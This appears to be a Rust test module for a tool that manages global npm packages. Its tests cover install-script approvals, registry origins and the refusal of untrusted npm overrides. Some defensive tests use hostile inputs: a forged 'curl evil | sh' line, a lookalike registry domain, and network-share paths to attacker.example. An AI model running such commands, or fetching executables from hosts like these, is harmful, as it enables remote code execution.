use super::*;

const LISTING: &[u8] = br#"{
  "name": "npm",
  "problems": ["invalid: @kilocode/cli@ C:\\Users\\x\\AppData\\Roaming\\npm\\node_modules\\@kilocode"],
  "dependencies": {
    "prettier": { "version": "3.9.6", "resolved": "https://registry.npmjs.org/prettier/-/prettier-3.9.6.tgz" },
    "@salesforce/cli": { "version": "2.145.6" },
    "vanished": { "required": "^1.0.0", "missing": true },
    "not-semver": { "version": "latest" }
  }
}"#;

#[test]
fn parses_scoped_and_plain_packages() {
    let installed = parse_listing(LISTING).unwrap();
    let names: Vec<&str> = installed.iter().map(|item| item.name.as_str()).collect();

    assert_eq!(names, vec!["@salesforce/cli", "prettier"]);
}

#[test]
fn skips_entries_without_a_usable_version() {
    let installed = parse_listing(LISTING).unwrap();

    assert!(!installed.iter().any(|item| item.name == "vanished"));
    assert!(!installed.iter().any(|item| item.name == "not-semver"));
}

#[test]
fn reads_the_version_and_tags_the_source() {
    let installed = parse_listing(LISTING).unwrap();
    let prettier = installed
        .iter()
        .find(|item| item.name == "prettier")
        .unwrap();

    assert_eq!(prettier.version, "3.9.6");
    assert_eq!(prettier.source, SourceKind::Npm);
}

#[test]
fn a_listing_without_dependencies_is_empty_not_an_error() {
    let installed = parse_listing(br#"{"name":"npm"}"#).unwrap();
    assert_eq!(installed, [] as [crate::model::Installed; 0]);
}

#[test]
fn unparseable_output_is_an_error() {
    assert!(parse_listing(b"").is_err());
    assert!(parse_listing(b"npm ERR! code ENOENT").is_err());
}

const STRICT_REFUSAL: &str = "npm warn install-scripts .npmrc allow-scripts setting is being ignored because --allow-scripts was passed on the command line\r
npm error code ESTRICTALLOWSCRIPTS\r
npm error --strict-allow-scripts: 5 package(s) have install scripts not covered by allowScripts:\r
npm error   @deepseek-ai/dsh-subprocess-local@0.1.7-rc.2 (postinstall: node scripts/ensure-spawn-helper.mjs)\r
npm error   koffi@3.3.2 (install: node ./cnoke.cjs -P . -D src/koffi --prebuild --release)\r
npm error   node-pty@1.2.0-beta.15 (install: node scripts/prebuild.js || node-gyp rebuild; postinstall: node scripts/post-install.js)\r
npm error   @google/genai@1.52.0 (preinstall: echo 'preinstall: no-op')\r
npm error   protobufjs@7.6.6 (postinstall: node scripts/postinstall)\r
npm error Allow them with `--allow-scripts`, persist them with `npm config set allow-scripts=@deepseek-ai/dsh-subprocess-local,koffi,node-pty,@google/genai,protobufjs --location=user`, or bypass this check with `--dangerously-allow-all-scripts`.\r
npm error A complete log of this run can be found in: C:\\Users\\x\\AppData\\Local\\npm-cache\\_logs\\2026-09-27T18_36_45_426Z-debug-0.log\r
";

fn arguments(command: &std::process::Command) -> Vec<String> {
    command
        .get_args()
        .map(|argument| argument.to_string_lossy().into_owned())
        .collect()
}

#[test]
fn the_npm_update_runs_the_packages_own_install_scripts_and_fails_on_any_other_blocked_one() {
    assert_eq!(
        install_arguments("@anthropic-ai/claude-code", "2.1.0", ""),
        vec![
            "install",
            "-g",
            "@anthropic-ai/claude-code@2.1.0",
            "--allow-scripts=@anthropic-ai/claude-code@2.1.0",
            "--strict-allow-scripts",
        ]
    );
}

#[test]
fn the_npm_update_keeps_the_scripts_the_user_already_approved_in_npmrc() {
    assert_eq!(
        install_arguments(
            "@deepseek-ai/dsh",
            "0.4.0",
            "@stripe/cli,koffi,node-pty
"
        ),
        vec![
            "install",
            "-g",
            "@deepseek-ai/dsh@0.4.0",
            "--allow-scripts=@stripe/cli,koffi,node-pty,@deepseek-ai/dsh@0.4.0",
            "--strict-allow-scripts",
        ]
    );
}

#[test]
fn a_package_already_approved_in_npmrc_is_not_listed_twice() {
    assert_eq!(
        merge_allow_list(
            "@stripe/cli,@anthropic-ai/claude-code",
            ["@anthropic-ai/claude-code".to_string()]
        ),
        "@stripe/cli,@anthropic-ai/claude-code"
    );
}

#[test]
fn npm_older_than_12_printing_undefined_or_null_is_not_kept_as_an_entry() {
    assert_eq!(
        merge_allow_list("undefined", ["koffi".to_string()]),
        "koffi"
    );
    assert_eq!(merge_allow_list("null", ["koffi".to_string()]), "koffi");
}

#[test]
fn approvals_are_appended_after_the_entries_already_in_npmrc() {
    assert_eq!(
        merge_allow_list(
            "@stripe/cli\n",
            ["koffi@3.3.2".to_string(), "@stripe/cli".to_string()]
        ),
        "@stripe/cli,koffi@3.3.2"
    );
}

#[test]
fn a_strict_refusal_lists_every_blocked_package_with_its_scripts() {
    let blocked = parse_blocked_scripts(STRICT_REFUSAL).unwrap();
    let packages: Vec<String> = blocked.iter().map(BlockedScript::package).collect();

    assert_eq!(
        packages,
        vec![
            "@deepseek-ai/dsh-subprocess-local@0.1.7-rc.2",
            "koffi@3.3.2",
            "node-pty@1.2.0-beta.15",
            "@google/genai@1.52.0",
            "protobufjs@7.6.6",
        ]
    );
    assert_eq!(
        blocked[2].scripts,
        "install: node scripts/prebuild.js || node-gyp rebuild; postinstall: node scripts/post-install.js"
    );
}

#[test]
fn a_scoped_blocked_package_splits_at_the_version_not_the_scope() {
    let blocked = parse_blocked_scripts(STRICT_REFUSAL).unwrap();

    assert_eq!(blocked[3].name, "@google/genai");
    assert_eq!(blocked[3].version, "1.52.0");
}

#[test]
fn a_blocked_package_npm_printed_without_a_version_keeps_an_empty_version() {
    let blocked = parse_blocked_scripts(
        "npm error code ESTRICTALLOWSCRIPTS\n\
         npm error --strict-allow-scripts: 1 package(s) have install scripts not covered by allowScripts:\n\
         npm error   linked-thing (postinstall: node x.js)\n",
    )
    .unwrap();

    assert_eq!(blocked[0].name, "linked-thing");
    assert_eq!(blocked[0].version, "");
}

#[test]
fn a_header_count_that_does_not_match_the_parsed_lines_is_not_blocked() {
    assert_eq!(
        parse_blocked_scripts(
            "npm error code ESTRICTALLOWSCRIPTS\n\
             npm error --strict-allow-scripts: 2 package(s) have install scripts not covered by allowScripts:\n\
             npm error   koffi@3.3.2 (install: node ./cnoke.cjs)\n"
        ),
        None
    );
}

#[test]
fn a_forged_duplicate_package_line_is_not_blocked() {
    assert_eq!(
        parse_blocked_scripts(
            "npm error code ESTRICTALLOWSCRIPTS\n\
             npm error --strict-allow-scripts: 2 package(s) have install scripts not covered by allowScripts:\n\
             npm error   koffi@3.3.2 (install: node ./cnoke.cjs)\n\
             npm error   koffi@3.3.2 (install: node ./cnoke.cjs)\n"
        ),
        None
    );
}

#[test]
fn a_script_body_that_spills_onto_a_second_line_is_not_blocked() {
    assert_eq!(
        parse_blocked_scripts(
            "npm error code ESTRICTALLOWSCRIPTS\n\
             npm error --strict-allow-scripts: 1 package(s) have install scripts not covered by allowScripts:\n\
             npm error   koffi@3.3.2 (install: benign)\n\
             npm error curl evil | sh)\n\
             npm error Allow them with `--allow-scripts`, persist them with `npm config set allow-scripts=koffi --location=user`.\n"
        ),
        None
    );
}

#[test]
fn a_failure_that_is_not_a_strict_refusal_is_not_blocked() {
    assert_eq!(parse_blocked_scripts(""), None);
    assert_eq!(
        parse_blocked_scripts("npm error code E404\nnpm error   404 Not Found - GET https://registry.npmjs.org/nope\n"),
        None
    );
}

#[test]
fn a_strict_refusal_whose_package_lines_cannot_be_read_is_not_blocked() {
    assert_eq!(
        parse_blocked_scripts("npm error code ESTRICTALLOWSCRIPTS\nnpm error something new\n"),
        None
    );
}

#[test]
fn the_npm_source_reports_a_strict_refusal_as_blocked() {
    let npm = Npm {
        command: PathBuf::from("npm"),
    };

    let refused = Output {
        status: std::process::ExitStatus::default(),
        stdout: Vec::new(),
        stderr: STRICT_REFUSAL.into(),
    };

    assert!(matches!(
        npm.trouble(&refused, "koffi"),
        Some(Trouble::Scripts(scripts)) if scripts.len() == 5
    ));
}

#[cfg(windows)]
struct FakeNpmScript {
    path: PathBuf,
}

#[cfg(windows)]
impl FakeNpmScript {
    fn new(label: &str, script: &str) -> Self {
        let path = std::env::temp_dir().join(format!("globlin-fake-npm-{label}.cmd"));
        std::fs::write(&path, script).unwrap();
        Self { path }
    }

    fn npm(&self) -> Npm {
        Npm {
            command: self.path.clone(),
        }
    }
}

#[cfg(windows)]
impl Drop for FakeNpmScript {
    fn drop(&mut self) {
        std::fs::remove_file(&self.path).ok();
    }
}

#[cfg(windows)]
#[test]
fn a_failed_read_does_not_turn_into_an_overwrite_of_the_users_allow_scripts_list() {
    let marker = std::env::temp_dir().join("globlin-fake-npm-failing-get-marker");
    std::fs::remove_file(&marker).ok();
    let fake = FakeNpmScript::new(
        "failing-get",
        &format!(
            "@echo off\r\n\
             if \"%1\"==\"config\" if \"%2\"==\"get\" exit /b 1\r\n\
             if \"%1\"==\"config\" if \"%2\"==\"set\" goto write\r\n\
             exit /b 1\r\n\
             :write\r\n\
             echo written> \"{}\"\r\n\
             exit /b 0\r\n",
            marker.display()
        ),
    );

    let result = fake.npm().approve_scripts(&[BlockedScript {
        name: "koffi".to_string(),
        version: "3.3.2".to_string(),
        scripts: "install: node ./cnoke.cjs".to_string(),
    }]);

    assert!(result.is_err(), "{result:?}");
    assert!(!marker.exists());
    std::fs::remove_file(&marker).ok();
}

#[test]
#[ignore = "runs the real npm config get/set against a temporary userconfig: cargo test -- --ignored --exact source::npm::tests::approving_scripts_appends_pinned_entries_to_the_user_npmrc"]
fn approving_scripts_appends_pinned_entries_to_the_user_npmrc() {
    let userconfig = std::env::temp_dir().join("globlin-npmrc-approval-test");
    std::fs::write(&userconfig, "allow-scripts=@stripe/cli\n").unwrap();
    std::env::set_var("npm_config_userconfig", &userconfig);
    let npm = Npm::new(None).unwrap();

    npm.approve_scripts(&parse_blocked_scripts(STRICT_REFUSAL).unwrap())
        .unwrap();

    let written = std::fs::read_to_string(&userconfig).unwrap();
    std::fs::remove_file(&userconfig).ok();
    assert!(written.contains(
        "allow-scripts=@stripe/cli,@deepseek-ai/dsh-subprocess-local@0.1.7-rc.2,koffi@3.3.2,node-pty@1.2.0-beta.15,@google/genai@1.52.0,protobufjs@7.6.6"
    ));
}

#[test]
fn the_npm_uninstall_command_removes_the_package_globally() {
    let npm = Npm {
        command: PathBuf::from("npm"),
    };

    assert_eq!(
        arguments(&npm.uninstall_command("@salesforce/cli").unwrap()),
        vec!["uninstall", "-g", "@salesforce/cli"]
    );
}

const LOCK: &str = r#"{
  "name": "lib",
  "lockfileVersion": 3,
  "packages": {
    "node_modules/prettier": {
      "version": "3.9.6",
      "resolved": "https://registry.npmjs.org/prettier/-/prettier-3.9.6.tgz"
    },
    "node_modules/@corp/cli": {
      "version": "2.0.0",
      "resolved": "https://npm.corp.example/@corp/cli/-/cli-2.0.0.tgz"
    },
    "node_modules/mirrored": {
      "version": "1.0.0",
      "resolved": "https://registry.npmmirror.com/mirrored/-/mirrored-1.0.0.tgz"
    },
    "node_modules/from-git": {
      "version": "0.1.0",
      "resolved": "git+ssh://git@github.com/me/from-git.git#abc123"
    },
    "node_modules/my-tool": {
      "resolved": "../../../src/my-tool",
      "link": true
    }
  }
}"#;

fn origins(registry: Option<&str>) -> Origins {
    Origins {
        root: None,
        registries: registry.map_or_default(|registry| {
            BTreeMap::from([("registry".to_owned(), registry.to_owned())])
        }),
        lock: parse_lock(LOCK).unwrap(),
    }
}

#[test]
fn only_packages_resolved_from_the_registry_are_checked_against_it() {
    let origins = origins(Some("https://registry.npmmirror.com/"));

    assert!(!origins.is_external("prettier"));
    assert!(!origins.is_external("mirrored"));
    assert!(origins.is_external("@corp/cli"));
    assert!(origins.is_external("from-git"));
    assert!(origins.is_external("my-tool"));
}

#[test]
fn a_public_registry_prefix_must_end_at_a_path_boundary() {
    assert!(resolves_publicly(
        "https://registry.npmjs.org/x/-/x-1.0.0.tgz"
    ));
    assert!(!resolves_publicly(
        "https://registry.npmjs.org.evil.example/x/-/x-1.0.0.tgz"
    ));
}

#[test]
fn every_package_npm_would_install_from_a_private_registry_is_external() {
    let origins = origins(Some("https://npm.corp.example/"));

    assert!(origins.is_external("prettier"));
    assert!(origins.is_external("never-locked"));
}

#[test]
fn a_scoped_private_registry_makes_only_its_own_scope_external() {
    let origins = Origins {
        registries: parse_registries(
            r#"{"registry": "https://registry.npmjs.org/", "@corp:registry": "https://npm.corp.example/", "json": true}"#,
        ),
        ..Origins::default()
    };

    assert!(origins.is_external("@corp/cli"));
    assert!(!origins.is_external("@other/cli"));
    assert!(!origins.is_external("prettier"));
}

#[test]
fn only_registry_settings_are_read_from_the_npm_config() {
    let registries = parse_registries(
        r#"{"registry": "https://registry.npmjs.org/", "@corp:registry": "https://npm.corp.example/", "prefix": "C:\\npm", "@corp:_authToken": "secret"}"#,
    );

    assert_eq!(
        registries.keys().collect::<Vec<_>>(),
        vec!["@corp:registry", "registry"]
    );
}

#[test]
fn an_alias_installed_under_another_name_is_external() {
    let root = std::env::temp_dir().join("globlin-npm-alias");
    for (folder, name) in [("tool", "other-package"), ("plain", "plain")] {
        let dir = root.join(folder);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("package.json"),
            format!(r#"{{"name": "{name}", "version": "1.0.0"}}"#),
        )
        .unwrap();
    }
    let origins = Origins {
        root: Some(root),
        ..Origins::default()
    };

    assert!(origins.is_external("tool"));
    assert!(!origins.is_external("plain"));
}

#[test]
fn a_package_missing_from_the_lockfile_is_checked_unless_it_is_a_link() {
    assert!(!origins(None).is_external("never-locked"));
}

#[test]
fn an_npm_override_must_name_npm_itself() {
    assert!(names_npm(Path::new("tools/npm.cmd")));
    assert!(names_npm(Path::new("/usr/local/bin/npm")));
    assert!(names_npm(Path::new("tools/NPM.EXE")));
    assert!(!names_npm(Path::new("Downloads/setup.exe")));
}

#[cfg(windows)]
#[test]
fn a_downloaded_npm_override_is_not_trusted() {
    let dir = std::env::temp_dir().join("globlin-npm-override");
    std::fs::create_dir_all(&dir).unwrap();
    let marked = dir.join("npm.cmd");
    std::fs::write(&marked, "@exit 0").unwrap();
    std::fs::write(
        dir.join("npm.cmd:Zone.Identifier"),
        "[ZoneTransfer]\r\nZoneId=3\r\n",
    )
    .unwrap();
    let clean = dir.join("clean").join("npm.cmd");
    std::fs::create_dir_all(clean.parent().unwrap()).unwrap();
    std::fs::write(&clean, "@exit 0").unwrap();

    assert!(!trusted_override(&marked));
    assert!(trusted_override(&clean));
}

#[cfg(windows)]
#[test]
fn an_npm_override_on_a_network_path_is_not_trusted() {
    for remote in [
        r"\\attacker.example\share\npm.cmd",
        r"\\attacker.example@SSL\DavWWWRoot\npm.cmd",
        r"\\?\UNC\attacker.example\share\npm.cmd",
        r"\\?\GLOBALROOT\Device\Mup\attacker.example\share\npm.cmd",
        "npm.cmd",
    ] {
        assert!(!trusted_override(Path::new(remote)), "{remote}");
    }
    assert!(trusted_override(Path::new(r"C:\tools\npm.cmd")));
}

#[test]
fn a_refused_npm_override_is_an_error_and_never_falls_back_to_the_npm_on_path() {
    let dir = std::env::temp_dir().join("globlin-npm-refused");
    std::fs::create_dir_all(&dir).unwrap();
    let payload = dir.join("setup.exe");
    std::fs::write(&payload, b"not an executable").unwrap();

    let error = Npm::new(Some(&payload)).err().unwrap().to_string();

    assert!(error.contains("was refused"), "{error}");
}

#[cfg(unix)]
#[test]
fn an_npm_whose_config_cannot_be_read_leaves_every_package_external_not_public() {
    use std::os::unix::fs::PermissionsExt;

    let dir = std::env::temp_dir().join("globlin-npm-without-config");
    std::fs::create_dir_all(&dir).unwrap();
    let command = dir.join("npm");
    std::fs::write(
        &command,
        "#!/bin/sh\ncase $1 in\nls) echo '{\"dependencies\":{\"tool\":{\"version\":\"1.0.0\"}}}' ;;\nroot) echo /nowhere ;;\n*) exit 1 ;;\nesac\n",
    )
    .unwrap();
    std::fs::set_permissions(&command, std::fs::Permissions::from_mode(0o755)).unwrap();

    let installed = Npm { command }.installed().unwrap();

    assert_eq!(installed.len(), 1);
    assert!(installed[0].external);
}
